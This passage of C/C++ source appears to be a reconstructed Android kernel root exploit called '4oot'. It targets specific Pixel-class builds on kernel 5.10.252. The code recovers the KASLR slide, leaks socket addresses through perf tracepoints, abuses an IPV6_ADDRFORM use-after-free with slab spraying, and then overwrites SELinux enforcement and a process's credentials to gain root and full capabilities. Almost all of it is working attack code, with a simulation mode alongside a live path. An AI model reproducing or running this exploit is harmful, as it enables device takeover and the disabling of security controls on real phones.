        ioctl(fd, FS_IOC_SETFLAGS, &flags);
    }
    close(fd);
}

static bool callchain_oracle_pair(const TargetProfile *p, uint64_t *slide_out, uint32_t *votes_out) {

    return sub_220664(p->oracle_sites, p->site_count, slide_out, votes_out) == 1;
}

static bool recover_kaslr_slide(const TargetProfile *p) {
    log_printf("[*] starting KASLR callchain oracle\n");

    for (unsigned pair = 1; pair <= 5; ++pair) {
        uint64_t s1 = 0, s2 = 0;
        uint32_t votes1 = 0, votes2 = 0;
        bool ok1 = callchain_oracle_pair(p, &s1, &votes1);
        bool ok2 = callchain_oracle_pair(p, &s2, &votes2);
        if (ok1 && ok2 && s1 == s2) {
            g_kernel_slide = s1;
            g_slide_known = 1;
            log_printf("[+] slide=%#llx from callchain oracle votes=%u\n",
                       (unsigned long long)s1, votes1);
            return true;
        }
        log_printf("[.] callchain oracle pair %u inconclusive (ok=%d/%d agree=%d)\n",
                   pair, ok1, ok2, 0);
    }
    log_printf("[-] callchain oracle did not recover a slide\n");
    return false;
}

static bool read_kernel_release(char *out, size_t n) {
    if (n) out[0] = 0;
#ifndef _WIN32
    struct utsname u;
    if (uname(&u) == 0) {
        strncpy(out, u.release, n - 1);
        out[n - 1] = 0;
        return true;
    }
#else
    (void)out; (void)n;
#endif
    return false;
}

static bool kernel_release_verified(const char *rel) {
    return rel && (!strcmp(rel, "5.10.252-g6deb404545b9") ||
                   !strcmp(rel, "5.10.252-g5f77d6a0d7d3"));
}

int main_reconstructed(int argc, char **argv) {
    setvbuf(stdout, nullptr, _IONBF, 0);

    if (argc >= 2 && strcmp(argv[1], "--wifi-trust") == 0)
        return mode_wifi_trust();
    if (argc >= 2 && strcmp(argv[1], "credwait") == 0) {
        helper_process_main();
    }

    char incremental[128] = {0}, fingerprint[256] = {0}, device[128] = {0};
    property_get("ro.build.version.incremental", incremental);
    property_get("ro.build.fingerprint", fingerprint);
    property_get("ro.product.device", device);

    if (!incremental[0]) read_build_prop("ro.build.version.incremental", incremental);
    if (!fingerprint[0]) read_build_prop("ro.build.fingerprint", fingerprint);
    if (!device[0])      read_build_prop("ro.product.device", device);
    if (!incremental[0]) run_getprop("ro.build.version.incremental", incremental);

    if (kSimulation && argc >= 3 && strcmp(argv[1], "--trace-profile") == 0) {
        if (!strcmp(argv[2], "panther")) {
            strcpy(incremental, "4183210024500610"); strcpy(device, "panther");
        } else if (!strcmp(argv[2], "eureka")) {
            strcpy(incremental, "53145330037100520"); strcpy(device, "eureka");
        } else if (!strcmp(argv[2], "q3sx")) {
            strcpy(incremental, "905200023201570"); strcpy(device, "panther");
        }
    }

    char kernel_rel[128] = {0};
    read_kernel_release(kernel_rel, sizeof(kernel_rel));
    log_printf("[*] build: incremental=%s device=%s kernel=%s fingerprint=%s\n",
               incremental[0]?incremental:"(none)", device[0]?device:"(none)",
               kernel_rel[0]?kernel_rel:"(none)",
               fingerprint[0]?fingerprint:"(none)");

    const TargetProfile *profile = nullptr;
    if (!strcmp(incremental, "4183210024500610") ||
        strstr(fingerprint, "/4183210024500610:") || strstr(fingerprint, "/4183210024500610/"))
        profile = &kPantherProfile;
    else if (!strcmp(incremental, "53145330037100520") ||
             strstr(fingerprint, "/53145330037100520:") || strstr(fingerprint, "/53145330037100520/"))
        profile = &kEurekaProfile;

    else if (!strcmp(incremental, "905200023201570") ||
             strstr(fingerprint, "/905200023201570:") || strstr(fingerprint, "/905200023201570/"))
        profile = &kPantherProfile;
    else {
        log_printf("[-] unsupported build: no hardcoded profile for incremental '%s'\n", incremental);
        log_printf("[-] supported increments: %s (panther), %s (eureka), %s (panther / 3S Xbox)\n",
                   "4183210024500610", "53145330037100520", "905200023201570");
        g_profile = nullptr;
        return 2;
    }
    if (kernel_rel[0] && !kernel_release_verified(kernel_rel))
        log_printf("[!] kernel '%s' is not one of the verified releases (%s, %s); offsets may not match\n",
                   kernel_rel, "5.10.252-g6deb404545b9", "5.10.252-g5f77d6a0d7d3");
    if (device[0] && strcmp(device, profile->device) != 0)
        log_printf("[!] product device '%s' differs from profile '%s'; trusting build incremental\n",
                   device, profile->name);
    g_profile = profile;
    log_printf("[*] 4oot: profile=%s\n", profile->name);
    log_printf("[*] profile offsets: cfi_jt=%#llx cred_ret=%#llx selinux=%#llx zero_page=%#llx sites=%u\n",
               (unsigned long long)profile->cfi_jump_table,
               (unsigned long long)profile->cred_return_site,
               (unsigned long long)profile->selinux_enforcing,
               (unsigned long long)profile->zero_marker, profile->site_count);

    cpu_set_t mask; CPU_ZERO(&mask); CPU_SET(2, &mask);
    if (sched_setaffinity(0, sizeof(mask), &mask) != 0)
        log_printf("[!] sched_setaffinity(%d): %s\n", 2, strerror(errno));
    memset(g_carrier_fds, 0xFF, sizeof(g_carrier_fds));
    memset(g_carrier_sends, 0, sizeof(g_carrier_sends));
    memset(g_capture_fds, 0xFF, sizeof(g_capture_fds));

    (void)recover_kaslr_slide(profile);

    unsigned loop_port = 0;
    int v4_listener = setup_v4_loopback_listener(0, &loop_port);
    if (v4_listener < 0) return 2;

    unsigned cpu = loop_port;
    if (read_selinux_enforce() == 1 && g_slide_known) {
        for (unsigned attempt = 0; attempt < 16; ++attempt) {
            log_printf("[trace] selinux write target=%#llx value=1 attempt=%u\n",
                       (unsigned long long)(g_kernel_slide + profile->selinux_enforcing), attempt);
            run_kernel_exploit_attempt(g_kernel_slide + profile->selinux_enforcing,
                                       1, 0, 0, cpu, attempt);
            if (kSimulation) g_sim_enforce = 0;
            if (wait_for_selinux_enforce(0, 49, 5000)) {
                log_printf("[+] selinux attempt %d enforce=0\n", attempt);
                break;
            }
            log_printf("[-] selinux attempt %d enforce=1\n", attempt);
        }
        if (!wait_for_selinux_enforce(0, 1, 0)) {
            log_printf("[-] SELinux enforcing write exhausted\n");
            return 6;
        }
    } else {
        log_printf("[-] selinux enforce unreadable; not writing\n");
    }

    char scratch_buf[256] = {};

    if (!g_tp_kmem_cache_alloc) {
        int id = sub_223578("kmem_cache_alloc");
        if (!id || !sub_223684((unsigned)id, scratch_buf)) {
            int found = 0;
            for (id = 1; id <= 19999; ++id)
                if (sub_223684((unsigned)id, scratch_buf)) { found = id; break; }
            id = found;
        }
        if (!id) log_printf("[-] kmem_cache_alloc tracepoint not found via perf\n");
        else {
            g_tp_kmem_cache_alloc = id;
            log_printf("[+] kmem_cache_alloc tracepoint id=%u (perf raw)\n", id);
        }
    }
    if (!g_tp_kmalloc_8k) {
        int id = sub_223578("kmalloc");
        if (!id || !sub_223908((unsigned)id)) {
            int found = 0;
            for (id = 1; id <= 19999; ++id)
                if (sub_223908((unsigned)id)) { found = id; break; }
            id = found;
        }
        if (!id) log_printf("[-] kmalloc 8k tracepoint not found via perf\n");
        else {
            g_tp_kmalloc_8k = id;
            log_printf("[+] kmalloc tracepoint id=%u (capture verify)\n", id);
        }
    }

    uint64_t helper_cred = 0;
    uint32_t ready = 0;
    if (kSimulation) {
        log_printf("[trace] fork credwait helper; handshake magic=0x%08x cmd='A' "
                   "self_slide=%#llx\n", (unsigned)HELPER_READY_MAGIC,
                   (unsigned long long)(g_kernel_slide + 0x820B1D0ULL));
        g_helper_pid = 4242; g_helper_req_fd = -1; g_helper_resp_fd = -1;
        ready = HELPER_READY_MAGIC;
    } else
    for (unsigned attempt = 0; attempt < 4; ++attempt) {
        int p2c[2], c2p[2];
        if (pipe(p2c) || pipe(c2p)) goto helper_failed;
        pid_t pid = sub_22C954();
        if (pid == 0) {

            dup2(p2c[0], 3); dup2(c2p[1], 4);
            int olds[4] = {p2c[0], p2c[1], c2p[0], c2p[1]};
            for (int k = 0; k < 4; ++k) if (olds[k] > 4) close(olds[k]);
            prctl(PR_SET_PDEATHSIG, SIGKILL);
            char *helper_argv[] = {(char*)"/proc/self/exe", (char*)"credwait", nullptr};
            execv("/proc/self/exe", helper_argv);
            log_printf("[-] helper execv: %s\n", strerror(errno));
            _exit(126);
        }
        if (pid < 0) {
            close(p2c[0]); close(p2c[1]); close(c2p[0]); close(c2p[1]);
            goto helper_failed;
        }
        close(p2c[0]); close(c2p[1]);
        g_helper_pid = pid; g_helper_req_fd = p2c[1]; g_helper_resp_fd = c2p[0];

        if (wait_read_exact(g_helper_resp_fd, &ready, 4, 8000) != 4 ||
            ready != HELPER_READY_MAGIC) {
            log_printf("[-] cred helper did not start (attempt %u, ready=%#x)\n",
                       attempt, ready);
            continue;
        }

        int cred_fd = -1; PerfRingState cred_rs = {};
        if (g_tp_kmem_cache_alloc && pid > 0) {
            cred_fd = perf_open_raw((unsigned)g_tp_kmem_cache_alloc, (unsigned)pid, "bytes_req == 168");
            if (cred_fd >= 0) {
                void *m = mmap_perf_ring(cred_fd, 266240);
                if (!m) { close(cred_fd); cred_fd = -1; }
                else {
                    cred_rs.base = (uint8_t*)m; cred_rs.len = 266240; cred_rs.fd = cred_fd;
                    ioctl(cred_fd, 0x2403 , 0);
                    ioctl(cred_fd, PERF_EVENT_IOC_ENABLE, 0);
                }
            }
        }
        if (sys_write(g_helper_req_fd, "A", 1) != 1 ||
            wait_read_exact(g_helper_resp_fd, &ready, 4, 8000) != 4 ||
            ready != HELPER_READY_MAGIC) {
            log_printf("[-] cred helper did not start (attempt %u)\n", attempt);
            if (cred_fd >= 0) { if (cred_rs.base) munmap(cred_rs.base, cred_rs.len); close(cred_fd); }
            continue;
        }
        uint64_t helper_slide = 0;
        if (wait_read_exact(g_helper_resp_fd, &helper_slide, 8, 8000) == 8)
            log_printf("[*] helper self slide=%#llx\n", (unsigned long long)helper_slide);

        helper_cred = finish_cred_leak_from_ring(&cred_rs, cred_fd, profile, helper_slide, attempt);
        if (!helper_cred) continue;
        break;
    }
helper_failed:
    if (g_helper_pid < 0 || !g_slide_known || !helper_cred) {
        log_printf("[-] cred leak / KASLR slide failed\n");
        return 3;
    }

    for (unsigned attempt = 0; attempt < 16; ++attempt) {

        int capture_fd = arm_cred_tracepoint(g_tp_kmem_cache_alloc);

        uint32_t cur_uid = 0;
        bool proc_ok = read_proc_uid_status(g_helper_pid, &cur_uid);
        if (!proc_ok) {
            log_printf("[+] attempt %u: helper uid unreadable (already zeroed?)\n", attempt);
        } else if (cur_uid == 0) {
            log_printf("[+] attempt %u: helper uid already 0\n", attempt);
        } else {
            if (run_kernel_exploit_attempt(helper_cred + 4, (int)cur_uid, 0, 0, cpu, attempt) == 0)
                goto uid_zeroed;
            log_printf("[-] attempt %u did not complete\n", attempt);
        }

        if (proc_ok || read_proc_uid_status(g_helper_pid, &cur_uid))
            wait_for_helper_uid_zero(g_helper_pid, 49, 5000);
uid_zeroed:

        HelperStatus st = {};
        bool got_report = read_helper_status(&st, 30000);
        if (!got_report) {
            log_printf("[!] attempt %u: no helper report after 30s, retrying read\n", attempt);
            sys_write(g_helper_req_fd, "Z", 1);
            got_report = wait_read_exact(g_helper_resp_fd, &st, sizeof(st), 20000) == sizeof(st)
                         && st.magic == HELPER_STATUS_MAGIC;
        }
        if (!got_report) {
            log_printf("[-] attempt %u: no helper report\n", attempt);
            disarm_cred_tracepoint(capture_fd);
            continue;
        }

        uint64_t post_cred = verify_post_setuid_cred(capture_fd, profile, st.reg_cred);
        disarm_cred_tracepoint(capture_fd);

        int parent_enforce = read_selinux_enforce();
        uint32_t parent_uid = 0; bool parent_ok = read_proc_uid_status(g_helper_pid, &parent_uid);
        log_printf("[+] child report: setuid(0)=%d resuid=%d/%d/%d self_proc_ok=%d self_proc_uid=%u "
                   "self_enforce=%d parent_proc_ok=%d parent_proc_uid=%u parent_enforce=%d\n",
                   0, st.resuid[0], st.resuid[1], st.resuid[2],
                   st.self_proc_ok, st.self_proc_uid, st.self_enforce,
                   parent_ok, parent_uid, parent_enforce);

        if (st.self_proc_ok && st.self_proc_uid == 0 && st.self_enforce == 0 &&
            parent_enforce == 0) {
            log_printf("4oot root=1 uid=0 enforce=0 child_report=1 proc_uid=0\n");
            log_printf("[+] post-setuid cred=%#llx (tracepoint=%d kmatch=%d reg=%#llx)\n",
                       (unsigned long long)(post_cred ? post_cred : helper_cred),
                       capture_fd >= 0, 0, (unsigned long long)st.reg_cred);

            if (post_cred && escalate_caps(post_cred, cpu, (int)(attempt * 16)) == 0)
                log_printf("4oot caps=full root=1 uid=0 enforce=0 child_report=1 proc_uid=0\n");
            else
                log_printf("[-] caps phase failed\n");

            sys_write(g_helper_req_fd, "R", 1);
            if (kSimulation) { stage2_post_exploit(); return 0; }
            for (;;) pause_forever();
        }
        log_printf("[-] root evidence incomplete: ok=%d self_proc_ok=%d self_proc_uid=%u "
                   "self_enforce=%d parent_proc_ok=%d parent_proc_uid=%u parent_enforce=%d\n",
                   0, st.self_proc_ok, st.self_proc_uid, st.self_enforce,
                   parent_ok, parent_uid, parent_enforce);
        log_printf("[-] attempt %u: setuid(0)=%d/%d\n", attempt, st.setuid0_rc, st.setuid0_errno);
    }
    log_printf("[-] exploit attempts exhausted\n");
    return 5;
}

static int run_kernel_exploit_attempt(uint64_t a1, int a2, uint64_t a3, int a4,
                                       unsigned cpu, unsigned attempt) {
    int   sockfds[3000];
    uint64_t leaked[3000];
    int   small_pipes[512][2];
    int   big_pipes[512][2];
    int   pressure[120];
    unsigned n_pressure = 0;
    int   leak_socks[64];
    int   child = -1, client = -1;
    uint32_t slab_order = 0;
    uint64_t slab_base = 0, slab_size = 0, mask = 0, xor_key = 0;
    uint64_t target = 0;
    uint64_t np = 0, page = 0, np_off = 0, fake = 0;
    bool armed = false, claimed = false;
    unsigned pinned = 0;
    unsigned sprayed = 0;
    int idx = -1;
    alignas(8) uint8_t pattern[32400] = {};
    uint8_t *spray_buf = (uint8_t*)malloc(32400);
    unsigned n_socks = 0;
    unsigned n_small = 0, n_big = 0;
    int cap_fd = -1;
    int rc = -1;
    PerfRingState cap_ring = {};
    struct sockaddr_in6 sin6 = {};
    struct sockaddr sa_unspec = {};
    struct sockaddr_in sin = {};
    struct linger lng = {1, 0};
    int addrform = 2, reuse = 1;
    socklen_t slen = sizeof(sin);

#if !defined(OOT4_LIVE_KERNEL_EXPLOIT) || defined(_WIN32)
    (void)a1; (void)a2; (void)a3; (void)a4; (void)cpu; (void)n_pressure;
    (void)leak_socks; (void)small_pipes; (void)big_pipes; (void)pressure;
    (void)slab_order; (void)xor_key; (void)claimed; (void)spray_buf;

    target = 0xFFFF888001234000ULL;
    np = target + 2344, page = np & ~0xFFFULL, fake = page | 0x200;
    log_printf("[trace] sub_220C60 target1=%#llx delta1=%d target2=%#llx delta2=%d "
               "cpu=%u attempt=%u\n", (unsigned long long)a1, a2,
               (unsigned long long)a3, a4, cpu, attempt);
    log_printf("[trace] A: 3000x socket(AF_INET6,SOCK_STREAM), IPV6_V6ONLY=0; "
               "perf filter=\"bytes_req == 2496\" -> alloc=2560\n");
    log_printf("[trace] C: order-3 32KB slab (12 x 2560B) target=%#llx np=%#llx "
               "(off=%#llx) fake=%#llx\n", (unsigned long long)target,
               (unsigned long long)np, (unsigned long long)(np & 0xFFF),
               (unsigned long long)fake);
    log_printf("[trace] D: connect(::ffff:127.0.0.1:%u), IPV6_ADDRFORM=2, "
               "connect(AF_UNSPEC), SO_REUSEADDR=1, bind/listen(8), "
               "connect loopback, accept4, SO_LINGER={1,0}\n", cpu);
    log_printf("[trace] F: perf kmalloc filter=\"bytes_req == 8192\"; "
               "512+512 pipes (32KB/256KB); 512 AF_UNIX SOCK_DGRAM socketpairs "
               "(4MB); 32400B pattern with np at 2560B strides\n");
    log_printf("[trace] G: 24 waves x 256 sends of 16000B datagrams "
               "(60us spacing); H: close(child) destructor trigger + "
               "recv() readback; delta=(%d,%d)\n", a2, a4);
    g_carrier_sends_total += 24 * 256;
    free(spray_buf);
    return 0;
#else
    for (int i = 0; i < 3000; ++i) { sockfds[i] = -1; leaked[i] = 0; }
    for (int i = 0; i < 512; ++i) {
        small_pipes[i][0] = small_pipes[i][1] = -1;
        big_pipes[i][0] = big_pipes[i][1] = -1;
    }
    for (int i = 0; i < 120; ++i) pressure[i] = -1;
    for (int i = 0; i < 64; ++i) leak_socks[i] = -1;

    if (g_tp_kmem_cache_alloc) {
        uint8_t *samples_buf = (uint8_t*)malloc(393216);
        if (samples_buf) {
            int pfd = perf_open_raw(g_tp_kmem_cache_alloc, 0, "bytes_req == 2496");
            void *map = (pfd >= 0) ? mmap_perf_ring(pfd, 266240) : nullptr;
            if (pfd < 0 || !map) {
                log_printf("[-] perf ring for socket leak failed\n");
                if (pfd >= 0) close(pfd);
                free(samples_buf); samples_buf = nullptr;
            } else {
                PerfRingState rs = {};
                rs.base = (uint8_t*)map; rs.len = 266240; rs.fd = pfd;
                ioctl(pfd, 0x2403 , 0);
                ioctl(pfd, PERF_EVENT_IOC_ENABLE, 0);
                int samples = 0;
                n_socks = 0;
                for (unsigned i = 0; i < 3000; ++i) {
                    int sfd = (int)syscall(NR_socket, AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
                    if (sfd < 0) {
                        log_printf("[!] socket(AF_INET6) #%d: %s\n", i, strerror(errno));
                        break;
                    }
                    int v6only = 0;
                    if (setsockopt(sfd, IPPROTO_IPV6, 26 , &v6only, 4) != 0) {
                        log_printf("[!] IPV6_V6ONLY: %s\n", strerror(errno));
                        close(sfd); break;
                    }
                    sockfds[i] = sfd; n_socks = i + 1;
                    if ((i & 0x1F) == 0 && samples < 0x2000)
                        samples += perf_read_samples(&rs, samples_buf + 48 * samples, 0x2000 - samples);
                }
                ioctl(pfd, PERF_EVENT_IOC_DISABLE, 0);
                if (samples < 0x2000)
                    samples += perf_read_samples(&rs, samples_buf + 48 * samples, 0x2000 - samples);
                munmap(map, 266240); close(pfd);
                unsigned n_leaked = 0;
                PerfSampleRec *rec = (PerfSampleRec*)samples_buf;
                for (int i = 0; i < samples && n_leaked < n_socks; ++i)
                    if (rec[i].bytes_req == 2496 && rec[i].bytes_alloc == 2560)
                        leaked[n_leaked++] = rec[i].ptr;
                free(samples_buf);
                if (n_leaked == n_socks && n_socks > 0) {
                    log_printf("[+] leaked %d TCPv6 socket addresses\n", (int)n_socks);
                } else {
                    log_printf("[-] leaked %d/%d socket addresses\n", (int)n_leaked, (int)n_socks);
                    for (unsigned i = 0; i < n_socks; ++i) { if (sockfds[i] >= 0) close(sockfds[i]); sockfds[i] = -1; }
                    n_socks = 0;
                }
            }
        }
    }
    if (n_socks == 0) {

        for (int i = 0; i < 3000; ++i) sockfds[i] = -1;
        for (int i = 0; i < 3000; ++i) leaked[i] = 0;
        int fn = sub_222A40(leak_socks, leaked, 64);
        for (int i = 0; i < fn; ++i) sockfds[i] = leak_socks[i];
        n_socks = (unsigned)fn;
    }
    if (n_socks == 0) goto cleanup;

    if (g_missed_block) {
        uint64_t hi = g_missed_block + 0x8000;
        unsigned hits = 0;
        for (unsigned i = 0; i < n_socks; ++i)
            if (leaked[i] >= g_missed_block && leaked[i] < hi) ++hits;
        if (hits) {
            log_printf("[*] previous missed block %#llx is back in tcp6 (%u objects)\n",
                       (unsigned long long)g_missed_block, hits);
            g_missed_block = 0;
        }
    }

    idx = find_fully_owned_slab(leaked, (int)n_socks, &slab_order, &slab_base);
    if (idx < 0) {
        log_printf("[-] no fully-owned slab found\n");
        goto cleanup;
    }
    slab_size = 4096ULL << slab_order;
    mask = ~(slab_size - 1);
    xor_key = slab_base ^ slab_size;
    target = leaked[idx];
    {
        int buddy_hits = 0;
        for (unsigned i = 0; i < n_socks; ++i)
            if (leaked[i] && ((leaked[i] & mask) == xor_key)) ++buddy_hits;
        log_printf("[+] attempt %u: target #%d addr=%#llx slab=%#llx order=%u buddy=%d\n",
                   attempt, idx, (unsigned long long)target,
                   (unsigned long long)slab_base, slab_order, buddy_hits != 0);
    }
    if (slab_order != 3) {
        log_printf("[-] no fully-owned order-3 slab in this batch\n");
        goto cleanup;
    }

    {
        int fd = sockfds[idx];
        sin6 = {};
        sa_unspec = {};
        sin = {};
        lng = {1, 0};
        addrform = 2; reuse = 1;
        sin6.sin6_family = AF_INET6;
        sin6.sin6_port = htons((uint16_t)cpu);
        sin6.sin6_addr.s6_addr[10] = 0xff; sin6.sin6_addr.s6_addr[11] = 0xff;
        sin6.sin6_addr.s6_addr[12] = 127;  sin6.sin6_addr.s6_addr[15] = 1;
        if (connect(fd, (struct sockaddr*)&sin6, sizeof(sin6)) != 0) {
            log_printf("[!] mapped connect: %s\n", strerror(errno)); goto cleanup;
        }
        if (setsockopt(fd, IPPROTO_IPV6, 1 , &addrform, 4) != 0) {
            log_printf("[!] IPV6_ADDRFORM: %s\n", strerror(errno)); goto cleanup;
        }
        sa_unspec.sa_family = AF_UNSPEC;
        if (connect(fd, &sa_unspec, sizeof(sa_unspec)) != 0 && errno != EAFNOSUPPORT) {
            log_printf("[!] connect(AF_UNSPEC): %s\n", strerror(errno)); goto cleanup;
        }
        if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &reuse, 4) != 0) {
            log_printf("[!] SO_REUSEADDR: %s\n", strerror(errno)); goto cleanup;
        }
        sin.sin_family = AF_INET; sin.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        if (bind(fd, (struct sockaddr*)&sin, sizeof(sin)) != 0) {
            log_printf("[!] bind: %s\n", strerror(errno)); goto cleanup;
        }
        if (listen(fd, 8) != 0) { log_printf("[!] listen: %s\n", strerror(errno)); goto cleanup; }
        slen = sizeof(sin);
        if (getsockname(fd, (struct sockaddr*)&sin, &slen) != 0) {
            log_printf("[!] getsockname: %s\n", strerror(errno)); goto cleanup;
        }
        client = (int)syscall(NR_socket, AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
        if (client < 0) { log_printf("[!] client socket: %s\n", strerror(errno)); goto cleanup; }
        if (connect(client, (struct sockaddr*)&sin, sizeof(sin)) != 0) {
            log_printf("[!] client connect: %s\n", strerror(errno)); goto cleanup;
        }
        child = accept4(fd, nullptr, nullptr, SOCK_CLOEXEC);
        if (child < 0) { log_printf("[!] accept(stale child): %s\n", strerror(errno)); goto cleanup; }
        if (setsockopt(child, SOL_SOCKET, SO_LINGER, &lng, sizeof(lng)) != 0)
            log_printf("[!] SO_LINGER: %s\n", strerror(errno));
        close(client); client = -1;
    }

    np = target + 2344;
    page = np & ~0xFFFULL;
    np_off = np & 0xFFF;
    fake = page | 0x200;

    if ((target & 7) != 0 || (((np_off - 296ULL) & 0xFFFFFFFFFFFFF1F8ULL) != 0)) {
        log_printf("[-] attempt %u: implausible target %#llx (np_off=%#llx)\n",
                   attempt, (unsigned long long)target, (unsigned long long)np_off);
        goto cleanup;
    }
    log_printf("[+] np=%#llx page=%#llx off=%#llx fake=%#llx\n",
               (unsigned long long)np, (unsigned long long)page,
               (unsigned long long)np_off, (unsigned long long)fake);

    if (g_tp_kmalloc_8k) {
        cap_fd = perf_open_raw(g_tp_kmalloc_8k, 0, "bytes_req == 8192");
        if (cap_fd < 0) { log_printf("[!] capture ring open failed; not arming this attempt\n"); goto cleanup; }
        void *cm = mmap_perf_ring(cap_fd, 266240);
        if (!cm) { close(cap_fd); cap_fd = -1; log_printf("[!] capture ring open failed; not arming this attempt\n"); goto cleanup; }
        cap_ring.base = (uint8_t*)cm; cap_ring.len = 266240; cap_ring.fd = cap_fd;
        ioctl(cap_fd, 0x2403 , 0);
        armed = true;
    }

    for (;;) {
        int pv[2];
        if (pipe(pv) != 0) break;
        if (fcntl(pv[1], 1031 , 0x8000) < 0) { close(pv[0]); close(pv[1]); break; }
        if (fcntl(pv[1], 1032 ) < 0x8000) { close(pv[0]); close(pv[1]); break; }
        small_pipes[n_small][0] = pv[0]; small_pipes[n_small][1] = pv[1]; ++n_small;
        if (n_small == 512) break;
    }
    for (;;) {
        int pv[2];
        if (pipe(pv) != 0) break;
        if (fcntl(pv[1], 1031, 0x40000) < 0) { close(pv[0]); close(pv[1]); break; }
        if (fcntl(pv[1], 1032) < 0x40000) { close(pv[0]); close(pv[1]); break; }
        big_pipes[n_big][0] = pv[0]; big_pipes[n_big][1] = pv[1]; ++n_big;
        if (n_big == 512) break;
    }
    if (n_big < 0x40 || n_small <= 0x1F) {
        log_printf("[-] only %d+%d pipes\n", (int)n_small, (int)n_big);
        goto cleanup_keep_child;
    }
    if (!armed) {
        static const char a[4096] = { 'A' };
        for (unsigned i = 0; i < n_small; ++i) {
            for (int k = 0; k < 8; ++k)
                if (write(small_pipes[i][1], a, 4096) != 4096) break;
        }
    }

    {

        uint64_t np256 = slab_base + 256, np512 = slab_base + 512;
        memset(pattern, 0, sizeof(pattern));
        for (int k = 0; k < 12; ++k) {
            uint64_t off = 2464ULL + 2560ULL * (uint64_t)k;
            uint64_t o1 = (off - 120) & 0x1F28;
            if ((o1 | 0x80) <= 0x1E78) *(uint64_t*)(pattern + 120 + o1) = np256;
            uint64_t o2 = ((uint16_t)off - 120) & 0x3F28;
            if ((o2 | 0x80) <= 0x3E80) *(uint64_t*)(pattern + 120 + o2) = np256;
            *(uint64_t*)(pattern + off) = np256;
        }
        if (a3) {
            for (int k = 0; k < 12; ++k) {
                uint64_t off = 2472ULL + 2560ULL * (uint64_t)k;
                uint64_t o1 = (off - 128) & 0x1F28;
                if (o1 <= 0x1DF0) *(uint64_t*)(pattern + 120 + o1 + 8) = np512;
                uint64_t o2 = ((uint16_t)off - 128) & 0x3F28;
                if (o2 <= 0x3DF8) *(uint64_t*)(pattern + 120 + o2 + 8) = np512;
                *(uint64_t*)(pattern + off) = np512;
            }
        }

        uint64_t cfi_rt = g_profile ? (g_profile->cfi_jump_table + g_kernel_slide) : 0;
        *(uint64_t*)(pattern + 0x118) = a1 - 232;
        *(uint64_t*)(pattern + 0x158) = 0;
        *(uint64_t*)(pattern + 0x160) = cfi_rt;
        *(uint64_t*)(pattern + 0x168) = 0;
        *(uint16_t*)(pattern + 0x17E) = 8;
        *(uint64_t*)(pattern + 0x1D0) = 0;
        *(uint32_t*)(pattern + 0x1E0) = (uint32_t)a2;
        *(uint32_t*)(pattern + 0x1E4) = 1;
        *(uint32_t*)(pattern + 0x1F0) = 2;
        if (a3) {
            *(uint64_t*)(pattern + 0x218) = a3 - 232;
            *(uint64_t*)(pattern + 0x258) = 0;
            *(uint64_t*)(pattern + 0x260) = cfi_rt;
            *(uint64_t*)(pattern + 0x268) = 0;
            *(uint16_t*)(pattern + 0x27E) = 8;
            *(uint64_t*)(pattern + 0x2D0) = 0;
            *(uint32_t*)(pattern + 0x2E0) = (uint32_t)a4;
            *(uint32_t*)(pattern + 0x2E4) = 1;
            *(uint32_t*)(pattern + 0x2F0) = 2;
        }
    }
    if (setup_carrier_socketpairs() != 0) goto cleanup_keep_child;

    pinned = select_pinned_sockets(sockfds, leaked, (int)n_socks, mask, xor_key,
                                   slab_base, g_carrier_fds, 120);
    for (unsigned i = 0; i < g_pressure_count; ++i) pressure[n_pressure++] = g_pressure_fds[i];

    for (int round = 0; round < 4; ++round) {
        uint8_t *sbuf = (uint8_t*)malloc(32400);
        if (sbuf) {
            memcpy(sbuf, pattern, 32400);
            for (int i = 0; i < 256; ++i) {
                if (g_carrier_fds[i][0] >= 0) {
                    int sfd = g_carrier_fds[i][1];
                    if (sfd < 0) continue;
                    if (send(sfd, sbuf, 7800, 64 ) == 7800) {
                        ++g_carrier_sends[i]; ++sprayed;
                    }
                    if (send(sfd, sbuf, 16000, 64 ) == 16000) {
                        ++g_carrier_sends[i]; ++sprayed;
                    }
                    if (send(sfd, sbuf, 32400, 64 ) == 32400) {
                        ++g_carrier_sends[i]; ++sprayed;
                    }
                }
            }
            free(sbuf);
        }
    }

    for (unsigned i = 0; i < n_socks; ++i) {
        if (leaked[i] && (leaked[i] & mask) == slab_base) {
            if (sockfds[i] >= 0) { close(sockfds[i]); sockfds[i] = -1; }
        }
    }
    if (sockfds[idx] >= 0) { close(sockfds[idx]); sockfds[idx] = -1; }

    for (unsigned i = 0; i < n_pressure; ++i) if (pressure[i] >= 0) { close(pressure[i]); pressure[i] = -1; }
    log_printf("[*] pinned %u, pressure %u\n", pinned, n_pressure);

    if (armed) {
        unsigned sent_total = 0;
        PerfSampleRec *cap_samples = (PerfSampleRec*)malloc(1024 * sizeof(PerfSampleRec));
        ioctl(cap_fd, 0x2403 , 0);
        ioctl(cap_fd, PERF_EVENT_IOC_ENABLE, 0);
        for (unsigned round = 0; round <= 11; ++round) {
            if (cap_samples) {
                for (unsigned i = 0; i < 256; ++i) {
                    int sfd = g_carrier_fds[i + 256][1];
                    if (g_carrier_fds[i + 256][0] >= 0 && sfd >= 0 &&
                        send(sfd, pattern, 7800, 64 ) == 7800) {
                        ++g_carrier_sends[i + 256];
                        ++sent_total;
                    }
                    usleep(60);
                }
                int got = perf_read_samples(&cap_ring, cap_samples, 1024);
                unsigned size_hits = 0, block_hits = 0;
                for (int j = 0; j < got; ++j) {
                    if (cap_samples[j].bytes_req == 0x2000 && cap_samples[j].bytes_alloc == 0x2000) {
                        ++size_hits;
                        uint64_t p = cap_samples[j].ptr;
                        if (p >= slab_base && p < slab_base + slab_size) {
                            ++block_hits;
                            if (p == slab_base) { claimed = true; break; }
                        }
                    }
                }
                if (claimed) {
                    log_printf("[+] capture: target %#llx claimed by kmalloc-8k after %u sends\n",
                               (unsigned long long)slab_base, sent_total);
                    break;
                }
                if (round >= 11) {
                    g_missed_block = slab_base;
                    log_printf("[!] capture: target %#llx not claimed after %u sends "
                               "(size_hits=%u block_hits=%u); child will be parked\n",
                               (unsigned long long)slab_base, sent_total, size_hits, block_hits);
                    break;
                }
            } else break;
        }
        sprayed += sent_total;
        free(cap_samples);
        ioctl(cap_fd, PERF_EVENT_IOC_DISABLE, 0);
        perf_close_capture(&cap_ring); cap_fd = -1;
        cap_ring.base = nullptr; cap_ring.len = 0; cap_ring.fd = -1;
    } else {
        memcpy(spray_buf, pattern, 32400);
